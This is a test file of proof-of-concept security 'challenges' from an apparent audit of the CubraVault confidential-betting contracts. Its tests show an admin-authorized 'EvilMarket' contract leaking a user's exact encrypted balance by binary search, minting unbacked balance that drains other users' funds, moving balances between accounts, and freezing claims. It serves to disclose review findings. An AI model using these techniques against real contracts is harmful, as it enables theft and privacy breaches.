// Challenger proofs of concept: what the vault admin (the Cubra team) can do through CubraVault.setMarket.
// CONFIDENTIALITY.md says the team "holds no decryption rights" and that balances are "never made public, by
// anyone, in any phase". These tests show that one admin transaction (setMarket) gives a contract of the team's
// choosing full power over every vault balance: read it exactly, move it, or mint against it. Each test PASSES
// when the problem is shown. Findings C-01 and H-05 in review/challenge/FINDINGS.md.

import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

import { getAddress } from 'viem';

import { DAY, ONE, createConnection, deployCubra } from '../helpers/cubra.js';

void describe('challenge: admin power over the vault', async function () {
  const connection = await createConnection();

  void it('challenge: a market the admin authorizes learns any user’s exact vault balance and hands it to a team address, leaving the balance unchanged and the ACL check on the balance handle clean', async function () {
    const c = await deployCubra(connection);
    const [victim, b2, b3, b4, b5, b6] = c.bettors;
    // The victim deposits an odd amount and bets, like a normal user.
    await c.fund(victim, 77_123_456n);
    for (const w of [b2, b3, b4, b5, b6]) await c.fund(w, 10n * ONE);
    const { id } = await c.createImported(DAY);
    await c.betHidden(victim, id, true, 10n * ONE);
    const truth = await c.vaultBalance(victim); // decrypted by the victim themself
    assert.equal(truth, 67_123_456n);

    // The admin deploys a contract of its choice and authorizes it. One public transaction.
    const evil = await c.viem.deployContract('EvilMarket' as never, [c.vault.address, c.addr(c.admin)] as never);
    const evilAddr = (evil as unknown as { address: `0x${string}` }).address;
    await c.wait(c.vault.write.setMarket([evilAddr, true]));
    assert.equal(await c.vault.read.isMarket([evilAddr]), true);

    const handleBefore = await c.vault.read.balanceOf([c.addr(victim)]);
    // Binary search, 8 bits per transaction (HCU depth), bits 31..0: enough for balances below 4,294 cUSDC.
    const e = evil as unknown as {
      write: Record<string, (args: unknown[], o?: unknown) => Promise<`0x${string}`>>;
      read: Record<string, (args: unknown[]) => Promise<`0x${string}`>>;
    };
    for (const from of [31, 23, 15, 7]) await c.wait(e.write.probe([c.addr(victim), from, 8]));
    await c.wait(e.write.reveal([c.addr(victim)]));

    // The team address now user-decrypts the victim's exact balance through the normal KMS flow.
    const learnedHandle = await e.read.learned([c.addr(victim)]);
    const learned = await c.decrypt64(learnedHandle, evilAddr, c.admin);
    assert.equal(learned, truth, 'the admin learned the exact balance');

    // The victim's balance is unchanged (new handle, same value), so the victim sees nothing.
    assert.equal(await c.vaultBalance(victim), truth);
    const handleAfter = await c.vault.read.balanceOf([c.addr(victim)]);
    assert.notEqual(handleAfter, handleBefore);
    // And a handle-based ACL check (what verify:acl and test/Privacy.ts do) still says only the victim can read it.
    assert.equal(await c.isAllowed(handleAfter, c.addr(c.admin)), false);
    // The leaked value lives in a new handle the victim never sees; the only public trace is the ACL's Allowed
    // event for that handle, plus the vault's MarketAuthorized event.
    assert.equal(await c.isAllowed(learnedHandle, c.addr(c.admin)), true);
    assert.notEqual(learnedHandle, handleAfter);
  });

  void it('challenge: a market the admin authorizes mints vault balance from nothing; withdraw pays it out of other users’ cUSDC and the last user to withdraw silently gets 0', async function () {
    const c = await deployCubra(connection);
    const [alice, bob, mallory] = c.bettors;
    await c.fund(alice, 50n * ONE);
    await c.fund(bob, 50n * ONE);
    // Vault holds 100 cUSDC; balances: Alice 50, Bob 50.

    const evil = await c.viem.deployContract('EvilMarket' as never, [c.vault.address, c.addr(c.admin)] as never);
    const evilAddr = (evil as unknown as { address: `0x${string}` }).address;
    const e = evil as unknown as { write: Record<string, (args: unknown[], o?: unknown) => Promise<`0x${string}`>> };
    await c.wait(c.vault.write.setMarket([evilAddr, true]));
    await c.wait(e.write.mint([c.addr(mallory), 60n * ONE]));
    assert.equal(await c.vaultBalance(mallory), 60n * ONE, 'Mallory has 60 that never reached the vault');

    await c.withdraw(mallory, 60n * ONE);
    assert.equal(await c.cusdcBalance(mallory), 60n * ONE, 'Mallory walked out with 60 real cUSDC');

    // 40 cUSDC are left in the vault for Alice's and Bob's 100. Alice takes 40 of hers; nothing is left for Bob.
    await c.withdraw(alice, 40n * ONE);
    assert.equal(await c.cusdcBalance(alice), 40n * ONE);
    const bobWallet = await c.cusdcBalance(bob);
    await c.withdraw(bob, 50n * ONE);
    // CubraVault.withdraw debits Bob's balance by what it asked the token to send, not by what the token sent:
    // the token's own select() sent 0 (the vault no longer holds 50), Bob's vault balance is gone anyway.
    assert.equal(await c.vaultBalance(bob), 0n, 'Bob was debited 50');
    assert.equal(await c.cusdcBalance(bob), bobWallet, 'and received nothing, without any revert');
  });

  void it('challenge: a market the admin authorizes moves any user’s whole balance to another account', async function () {
    const c = await deployCubra(connection);
    const [victim, , , , , , thief] = c.bettors;
    await c.fund(victim, 42n * ONE);
    const evil = await c.viem.deployContract('EvilMarket' as never, [c.vault.address, c.addr(c.admin)] as never);
    const evilAddr = (evil as unknown as { address: `0x${string}` }).address;
    const e = evil as unknown as { write: Record<string, (args: unknown[], o?: unknown) => Promise<`0x${string}`>> };
    await c.wait(c.vault.write.setMarket([evilAddr, true]));
    await c.wait(e.write.take([c.addr(victim), c.addr(thief), 42n * ONE]));
    assert.equal(await c.vaultBalance(victim), 0n);
    assert.equal(await c.vaultBalance(thief), 42n * ONE);
  });

  void it('challenge: the admin can freeze every claim and bet by de-authorizing the markets contract (stakes stay locked)', async function () {
    const c = await deployCubra(connection);
    const players = c.bettors.slice(0, 6);
    for (const w of players) await c.fund(w, 10n * ONE);
    const { id } = await c.createImported(DAY);
    for (const [i, w] of players.entries()) await c.betHidden(w, id, i < 3, 2n * ONE);
    assert.equal(await c.closeAndCheck(id), true);
    await c.wait(c.markets.write.resolve([id, true], { account: c.oracle.account }));
    await c.settle(id, 13);

    await c.wait(c.vault.write.setMarket([c.markets.address, false]));
    await c.viem.assertions.revertWithCustomError(
      c.markets.write.claim([id], { account: players[0].account }),
      c.vault,
      'CubraVaultOnlyMarket',
    );
    // Ownership is a single Ownable key: it can also be handed to anyone in one step.
    await c.wait(c.vault.write.transferOwnership([c.addr(players[5])]));
    assert.equal(getAddress(await c.vault.read.owner()), getAddress(c.addr(players[5])));
  });
});
